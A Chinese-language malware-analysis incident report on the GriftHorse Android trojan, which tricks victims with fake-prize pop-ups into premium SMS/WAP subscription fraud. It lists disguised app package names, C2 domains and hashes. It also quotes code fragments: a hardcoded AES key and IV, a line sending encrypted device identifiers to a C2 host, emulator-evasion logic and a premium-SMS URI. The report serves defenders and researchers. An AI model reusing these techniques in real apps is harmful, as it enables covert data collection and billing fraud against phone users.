# [事件] GriftHorse假工具应用高频弹窗中奖诱导手机号订阅扣费集群

* **攻击类型**：金融欺诈 · 恶意移动应用伪装诱骗与运营商增值服务（Premium SMS/WAP）隐蔽订阅扣费
* **活跃时间与地区**：2020 年 11 月起活跃，样本最后更新时间可追溯至 2021 年 4 月，Zimperium zLabs 于 2021 年 9 月公开披露 · 覆盖全球 70 余个国家和地区 · 累计感染超 1000 万台 Android 设备；报告披露的 70 余款代表性应用仅 Google Play 装机区间合计达 4,287,470 至 17,345,450 次；单名受害者每月被扣费逾 30 欧元（约 36 欧元/月），早期未退订受害者累计损失超 200 欧元，团伙月均非法营收达数百万欧元、总涉案金额或达数亿欧元量级
* **涉事软件与样本**：
  * **恶意家族与框架**：GriftHorse Android Trojan（基于 Apache Cordova 跨平台混合框架构建，集成 React Native AppsFlyer 插件及 Facebook Connect 插件）
  * **涉事应用规模与代表性伪装应用（总计超 200 款，覆盖翻译、心率监测、定位、来电拦截、录音、宗教指南针、相机滤镜、壁纸与小游戏等）**：
    * 高装机（50 万–100 万次）：`Handy Translator Pro`（`com.tra.nslat.orpro.htp`）
    * 中高装机（10 万–50 万次）：`Heart Rate and Pulse Tracker`（`com.heartratteandpulsetracker`）、`Geospot: GPS Location Tracker`（`com.geospot.location.glt`）、`iCare – Find Location`（`com.icare.fin.loc`）、`My Chat Translator`（`my.chat.translator`）、`Bus – Metrolis 2021`（`com.bus.metrolis.s`）、`Free Translator Photo`（`com.free.translator.photo.am`）、`Locker Tool`（`com.locker.tul.lt`）、`Fingerprint Changer`（`com.fin.gerp.rint.fc`）、`Call Recoder Pro`（`com.coll.rec.ord.er`）、`Instant Speech Translation`（`instant.speech.translation`）、`Racers Car Driver`（`racers.car.driver`）、`Slime Simulator`（`slime.simu.lator`）、`Keyboard Themes`（`keyboard.the.mes`）、`What’s Me Sticker`（`whats.me.sticker`）、`Amazing Video Editor`（`amazing.video.editor`）、`Safe Lock`（`sa.fe.lock`）、`Heart Rhythm`（`heart.rhy.thm`）、`Smart Spot Locator`（`com.sma.spot.loca.tor`）、`CutCut Pro`（`cut.cut.pro`）、`OFFRoaders – Survive`（`com.offroaders.survive`）、`Phone Finder by Clapping`（`com.phon.fin.by.cl.ap`）、`Bus Driving Simulator`（`com.drive.bus.bds`）、`Fingerprint Defender`（`com.finger.print.def`）、`Lifeel – scan and test`（`com.lifeel.scanandtest`）、`Launcher iOS 15`（`com.la.so.uncher.io`）
    * 其余披露应用（10–10 万次装机区间）：`com.gunt.ycoon.dle`（Idle Gun Tycoon）、`com.scan.asdn`（Scanner App Scan Docs & Notes）、`com.chat.trans.alm`（Chat Translator All Messengers）、`com.hunt.contact.ro`（Hunt Contact）、`com.lco.nylco`（Icony）、`horoscope.fortune.com`（Horoscope : Fortune）、`fit.ness.point`（Fitness Point）、`com.qub.la`（Qibla AR Pro）、`com.heartrateandmealtracker`（Heart Rate and Meal Tracker）、`com.mneasytrn.slator`（Mine Easy Translator）、`com.phone.control.blockspamx`（PhoneControl Block Spam Calls）、`com.paral.lax.paper.thre`（Parallax paper 3D）、`com.photo.translator.spt`（SnapLens – Photo Translator）、`com.qibl.apas.dir`（Qibla Pass Direction）、`com.caollerrrex`（Caller-x）、`com.cl.ap`（Clap）、`com.eff.phot.opro`（Photo Effect Pro）、`com.icon.nec.ted.trac.ker`（iConnected Tracker）、`com.smal.lcallrecorder`（Smart Call Recorder）、`com.hor.oscope.pal`（Daily Horoscope & Life Palmestry）、`com.qiblacompasslocatoriqez`（Qibla Compass (Kaaba Locator)）、`com.proo.kie.phot.edtr`（Prookie-Cartoon Photo Editor）、`com.qibla.ultimate.qu`（Qibla Ultimate）、`com.truck.roud.offroad.z`（Truck – RoudDrive Offroad）、`com.gpsphonuetrackerfamilylocator`（GPS Phone Tracker – Family Locator）、`com.call.recorder.cri`（Call Recorder iCall）、`com.pikcho.editor`（PikCho Editor app）、`com.streetprocarsracingss`（Street Cars: pro Racing）、`com.cinema.hall`（Cinema Hall: Free HD Movies）、`com.ivlewepapallr.bkragonucd`（Live Wallpaper & Background）、`com.in1.tel.ligent.trans.lt.pro`（Intelligent Translator Pro）、`com.aceana.lyzzer`（Face Analyzer）、`com.tueclert.ruercder`（TrueCaller & TrueRecoder，仿冒合法应用 Truecaller）、`com.trans.lator.txt.voice.pht`（iTranslator_ Text & Voice & Photo）、`com.puls.rat.monik`（Pulse App – Heart Rate Monitor）、`com.vidphoremanger`（Video & Photo Recovery Manager 2）、`online.expresscredit.com`（Быстрые кредиты 247）、`fit.ness.trainer`（Fitness Trainer）、`com.clip.buddy`（ClipBuddy）、`vec.tor.art`（Vector arts）、`ludo.speak.v2`（Ludo Speak v2.0）、`battery.live.wallpaperhd`（Battery Live Wallpaper 4K）、`com.heartrateproxhealthmonitor`（Heart Rate Pro Health Monitor）、`com.locatorqiafindlocation`（Locatoria – Find Location）、`com.gtconacer`（GetContacter）、`ph.oto.lab`（Photo Lab）、`com.phoneboster`（AR Phone Booster – Battery Saver）、`com.translator.arabic.en`（English Arabic Translator direct）、`com.vpn.fast.proxy.fep`（VPN Zone – Fast & Easy Proxy）、`com.projector.mobile.phone`（100% Projector for Mobile Phone）、`com.forza.mobile.ult.ed`（Forza H Mobile 4 Ultimate Edition）、`com.sticky.slime.sim.asmr.nws`（Amazing Sticky Slime Simulator ASMR）、`com.clap.t.findz.m.phone`（Clap To Find My Phone）、`com.mirror.scree.n.cast.tvv`（Screen Mirroring TV Cast）、`com.frcallworwid`（Free Calls WorldWide）、`locator.plus.my`（My Locator Plus）、`com.isalamqciqc`（iSalam Qibla Compass）、`com.lang.tra.nslate.ltef`（Language Translator-Easy&Fast）、`com.wifi.unlock.pas.pro.x`（WiFi Unlock Password Pro X）、`com.chat.live.stream.pvc`（Pony Video Chat-Live Stream）、`com.zodiac.hand`（Zodiac : Hand）、`com.lud.gam.ecl`（Ludo Game Classic）、`com.locx.findx.locx`（Loca – Find Location）、`com.easy.tv.show.ets`（Easy TV Show）、`com.qiblaquran`（Qibla correct Quran Coran Koran）、`com.dat.ing.app.sw.mt`（Dating App – Sweet Meet）、`com.circ.leloca.fi.nder`（R Circle – Location Finder）、`com.taggsskconattc`（TagsContact）、`com.ela.salaty.musl.qibla`（Ela-Salaty: Muslim Prayer Times & Qibla Direction）、`com.qiblacompassrtvi`（Qibla Compass）、`com.soul.scanner.check.yh`（Soul Scanner – Check Your）、`com.chat.video.live.ciao`（CIAO – Live Video Chat）、`com.plant.camera.identifier.pci`（Plant Camera Identifier）、`com.call.colop.chan.cc`（Color Call Changer）、`com.squishy.pop.it`（Squishy and Pop it）、`com.keyboard.virt.projector.app`（Keyboard: Virtual Projector App）、`com.scanr.gdp.doc`（Scanner Pro App: PDF Document）、`com.qrrea.derpro`（QR Reader Pro）、`com.f.x.key.bo.ard`（FX Keyboard）、`photoeditor.frame.com`（You Frame）、`call.record.prov`（Call Record Pro）、`com.isl.srick.ers`（Free Islamic Stickers 2021）、`com.qr.code.reader.scan`（QR Code Reader – Barcode Scanner）、`com.scan.n.ray`（Bag X-Ray 100% Scanner）、`com.phone.caller.screnn`（Phone Caller Screen 2021）、`com.trnsteito.nneapp`（Translate It – Online App）、`com.mobthinfind`（Mobile Things Finder）、`com.piriufffcaer`（Proof-Caller）、`com.hones.earcy.laof`（Phone Search by Clap）、`com.secontranslapro`（Second Translate PRO）、`cal.ler.ids`（CallerID）、`com.camera.d.plan`（3D Camera To Plan）、`com.qib.find.qib.di`（Qibla Finder – Qibla Direction）、`com.stick.maker.waps`（Stickers Maker for WhatsApp）、`com.qbbl.ldironwach`（Qibla direction watch (compass)）、`com.bo.ea.lesss.piano`（Piano Bot Easy Lessons）、`com.seond.honen.umber`（CallHelp: Second Phone Number）、`com.faspulhearratmon`（FastPulse – Heart Rate Monitor）、`com.alleid.pam.lofhys`（Caller ID & Spam Blocker）、`com.free.coupon2021`（Free Coupons 2021）、`com.kfc.saudi.delivery.coupons`（KFC Saudi – Get free delivery and 50% off coupons）、`com.skycoach.gg`（Skycoach）、`com.live.chat.meet.hoo`（HOO Live – Meet and Chat）、`easy.bass.booster`（Easy Bass Booster）、`com.coupongiftsnstashop`（Coupons & Gifts: InstaShop）、`com.finnccontat`（FindContact）、`com.aunch.erios.drog`（Launcher iOS for Android）、`com.blo.cced.als.pam.rzd`（Call Blocker-Spam Call Blocker）、`com.ivemobibercker`（Live Mobile Number Tracker）
  * **C2 与三阶段跳转域名体系**：
    * 一阶段域名（每款应用独立配置，实行“不复用”策略以规避特征黑名单，共披露 130 余个域名），例如：`https://hotofecro.com/`、`https://heartratteandpulsetracker.com/`、`https://mychattranslator.club/`、`https://callrecordpro.club/`、`https://expresscreditcash.com/`、`https://kfcwsa.com/` 等
    * 二阶段统一中转域名：`https://678ikmbtui.com/`
    * 三阶段地理定制领奖/付费诱导域名（共披露 23 个），包括：`https://safe-link.mobi`、`https://at.gogameportal.club`、`https://activate-your-account-now.com`、`https://continue-to-get-content-now.com`、`https://your-access-here.com`、`https://app.buenosocial.club`、`https://join.crazymob.co`、`https://vl.denrok.space`、`http://www.timpromos.com.br`、`https://campaignmanager.fun.moobig.com`、`https://get-your-access-now.com`、`http://v.mobzones.com`、`http://mt2-sdp4.mt-2.co:8010`、`https://go.whatabookmark.com`、`https://lp.shoopadoo.com`、`https://es.mobiplus.me`、`https://af.to.123games.club`、`https://be.startdownload.mobi`、`https://za.startdownload.mobi`、`http://n.appspool.net`、`https://wap.trend-tech.net`、`https://fr.chillaxgames.mobi`、`https://tracking.hexilo.com`
  * **高危交互与数据采集能力**：本地通知高频推送（`cordova.plugins.notification.local`）、应用内浏览器与系统浏览器劫持（`cordova.InAppBrowser`）、WebView JavaScript Interface 跨层调用采集设备 `IMEI`/`IMSI`/Google Advertising ID（`AAID`）及发起 `sms:` URI 短信拉起
  * **代表性 SHA-256 哈希（原文共计披露 130 余组，以下列举部分样本标识）**：`ff416417d3dd92f8451cdd9dcce5ef78922e7e2c8f4d35113fbc549eac207d4f`、`f0d855e9c861df0e259017b7db005cadceb5046e9325551d05490681d35799a9`、`ce0ce6380207ebb5d9bb735a193be8cdec9ae60140c6dfa261f6632d18a89bf7`、`b7501b603c603d314b3653cfed74c92db88d16095150fd4e446bd1c5dd46a10a`、`91384eaebda21e297bf9fdb0d33e8e41e8e9548a3440c73e34b8c16c3b3904f6`、`929fecf19a3e7732123d6619e179717148d570ea6ea2f6505ad2e3da373699f8`、`6e43d1ffb0625546b8847e893c117ca28100cd1f443beba496162ef3cded8354`、`4ea94dcb7efc2697b169b4d4c683bc0c400e7df200a5e2596652d0bfe9b85f25`（完整哈希清单见原始 Zimperium IOC 附录）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与引流（伪装刚需工具大规模上架商店）

* **行为序列与强迫交互**：
  1. 攻击团伙利用跨平台开发框架批量生成逾 200 款看似无害的实用与娱乐应用，涵盖翻译、录音、心率监测、GPS 定位、骚扰拦截、相机修图、壁纸与小游戏等高需求品类，甚至仿冒知名应用名称（如 `TrueCaller & TrueRecoder` 蹭用 `Truecaller` 声誉）。
  2. 攻击者使用大量独立开发者账号与互不复用的配置域名，同时在 Google Play 官方商店和第三方非安全应用商店分发，且在商店描述与权限申请清单中刻意表现得正常、低风险，以降低用户与平台审核警觉。
  3. Zimperium 报告披露后 Google Play 已下架涉事应用，但相关恶意 APK 仍长期留存在第三方应用商店供侧载下载。
* **真实诱骗原话 / 界面文案**：原文未披露商店详情页具体宣传文案，仅指出涉事应用在商店描述与权限请求上伪装成无害工具。

#### 阶段 2：安装启动、动态解密与首轮 C2 握手

* **行为序列与强迫交互**：
  1. 用户安装并启动应用后，APK 内的 `DecryptResource` 插件（继承自 `CordovaPlugin`）使用内置 `AES/CBC/PKCS5Padding` 密钥与 IV 动态解密 `assets/www` 目录下的 `.htm`、`.html`、`.js`、`.css` 加密资源，并由 `WebView` 加载 `index.html`。
  2. `js/index.js` 中的 `onDeviceReady()` 收集设备广告标识（`AAID`/`IDFA`）、本地存储的 `lastUrl`、推送启动标记 `isFromPush`、AppsFlyer 唯一标识 `AppsFlyerUID` 及 Facebook 延迟深度链接参数（`fb_deeplink`），封装为 `appConf` 对象后调用 `GetData()`。
  3. `GetData()` 将 `appConf` 序列化并 AES 加密、Base64 编码后置于参数 `d` 中，通过 `XMLHttpRequest` POST 至各应用独立硬编码的一阶段 C2 域名（如 `https://hotofecro.com/`）。
  4. 一阶段 C2 返回加密 JSON 配置（含 `push` 推送策略、`url`、环境检测开关 `nocheck`、`auto` 等）；客户端同时调用 `cordova.InAppBrowser.open.check` 检测环境是否为虚拟机（`device.isVirtual`）或存在异常，若未开启 `nocheck` 则终止后续恶意跳转以逃避沙箱动态分析。
* **真实诱骗原话 / 界面文案**：本阶段为静默初始化与反分析环境校验，无前端可见诱骗话术。

![阶段 2 实景（报告原图）：DecryptResource 插件硬编码密钥与加密静态资源扩展名列表](../../../../assets/report_screenshots/p3_ff/zimperium-com-8b9afd7ee3_194ecc9e.png)

![阶段 2 实景（报告原图）：index.js 中 onDeviceReady 采集设备与归因标识并触发 GetData](../../../../assets/report_screenshots/p3_ff/zimperium-com-8b9afd7ee3_5005ef5e.png)

#### 阶段 3：高频虚假中奖弹窗轰炸与地理定制页面诱导

* **行为序列与强迫交互**：
  1. 若通过环境检测，应用依据一阶段 C2 返回的 `appConf.cc.push` 参数调用 `SetupPush(appConf.cc.push)`，在设备通知栏与屏幕端启动高频虚假中奖提醒。
  2. 攻击配置设定每小时至少弹出 5 次中奖通知与屏幕提示框，持续反复重现，直至不胜其烦或心存好奇的用户最终点击接受领奖。
  3. 用户点击通知或触发 `appConf.cc.auto == true` 后，应用通过 `cordova.InAppBrowser.open`（或系统浏览器 `_system`）携归因参数访问二阶段统一 C2 域名 `https://678ikmbtui.com/`；二阶段服务器依据访问者源 IP 所属国家与地区，将其重定向至对应母语的第三阶段领奖钓鱼页（共监测到 23 个以上三阶段域名）。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（屏幕与通知栏高频弹窗）】**
> * 弹窗反复向受害者通报其已赢得奖品且必须立即领取（原文："letting them know they had won a prize and needed to claim it immediately"），每小时至少重现 5 次，直到用户点击接受为止（原文："These pop-ups appear and re-appear with alarming frequency, until the user finally relents."）。
>
> **【页面按钮与验证交互文案】**
> * 变体一界面按钮：`"Continue"` / `"Click"`（「继续」/「点击」）
> * 变体二网页诱导表单（原文转述）：以本地母语要求受害者在领奖网页中输入个人手机号码以完成“领奖资格验证”（原文："where they are asked to submit their phone numbers for verification"）。

![阶段 3 实景（报告原图）：GetData 解析 C2 下发推送配置并拉起 InAppBrowser 跳转载荷页](../../../../assets/report_screenshots/p3_ff/zimperium-com-8b9afd7ee3_3d83fb18.png)

#### 阶段 4：付费短信/WAP 订阅扣费与持续隐蔽收割

* **行为序列与强迫交互**：
  1. 第三阶段钓鱼页内嵌恶意 JavaScript，并通过 WebView `JavaScript Interface` 与原生应用层交互，读取设备 `IMEI`、`IMSI` 等敏感识别信息。
  2. 扣费变体一（直接拉起扣费短信）：受害者点击网页上的 `"Continue"` 或 `"Click"` 按钮后，页面解析并触发恶意 `sms:` URI（例如 `sms:1252?body=TREND frcql1sm`），直接向高价增值短号发送订购指令。
  3. 扣费变体二（手机号注册代扣）：页面要求受害者填写并提交手机号至后端注册，随后触发与变体一相同的高价付费增值服务订阅逻辑。
  4. 受害者话费账单随即绑定每月逾 30 欧元（约 36 欧元/月）的增值服务暗扣；由于手机小屏幕遮蔽、本地语言页面带来的心理信任以及运营商账单滞后性，受害者往往在数月后才察觉扣费且极难追回资金。
* **真实诱骗原话 / 界面文案**：本阶段主要为后台静默注册及系统短信拉起，网页端沿用阶段 3 的母语领奖验证与继续按钮文案。

---

### 真实样本静态逆向与代码对抗特征

* **Apache Cordova 资源动态解密机制**：恶意 APK 将真实网页与脚本载荷加密存放于 `assets/www` 中，绕过传统静态特征扫描；Java 层核心解密类为 `DecryptResource extends CordovaPlugin`：
  * `CRYPT_IV`: `"hhqsKItp7SPbtxQt"`
  * `CRYPT_KEY`: `"CIxLhrePA5/rJhzrVLNVe0LGDYzt+VKK"`
  * `CRYPT_FILES`: `new String[]{".htm", ".html", ".js", ".css"}`
  * 解密算法：`AES/CBC/PKCS5Padding`，解密后由 WebView 加载 `index.html`。
* **一阶段 C2 加密通信与沙箱对抗逻辑（`js/index.js`）**：
  * `appConf.app_url` 为每个包独立配置的一阶段域名（如 `'https://hotofecro.com/'`），上报负载通过 `xhr.send("d=" + btoa(EncryptMsg(JSON.stringify(appConf))))` 发送。
  * 沙箱与仿真环境规避：通过 `cordova.InAppBrowser.open.check` 检测 `res.check !== true || res.pack > 0 || device.isVirtual`，若未由 C2 显式下发 `nocheck` 标志，则直接 `return false` 中止加载二阶段 URL；同时二、三阶段服务器严格依据请求来源 IP 的地理位置返回对应国家语言与计费通道，规避安全研究沙箱与跨区静态爬虫。
  * 应用内浏览器参数伪装：调用 `cordova.InAppBrowser.open(appConf.cc.url + AdvData, br_target, 'location=no,extracaption=com.facebook.katana', EncryptMsg(appConf.cc.pname))`，隐藏地址栏（`location=no`）并设置额外标题标识，降低用户对外部陌生域名的戒备。
* **恶意短信 URI 触发示例**：
  * `sms:1252?body=TREND frcql1sm`

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [GriftHorse Android Trojan Steals Millions from Over 10 Million Victims Globally - Zimperium](https://zimperium.com/blog/grifthorse-android-trojan-steals-millions-from-over-10-million-victims-globally)
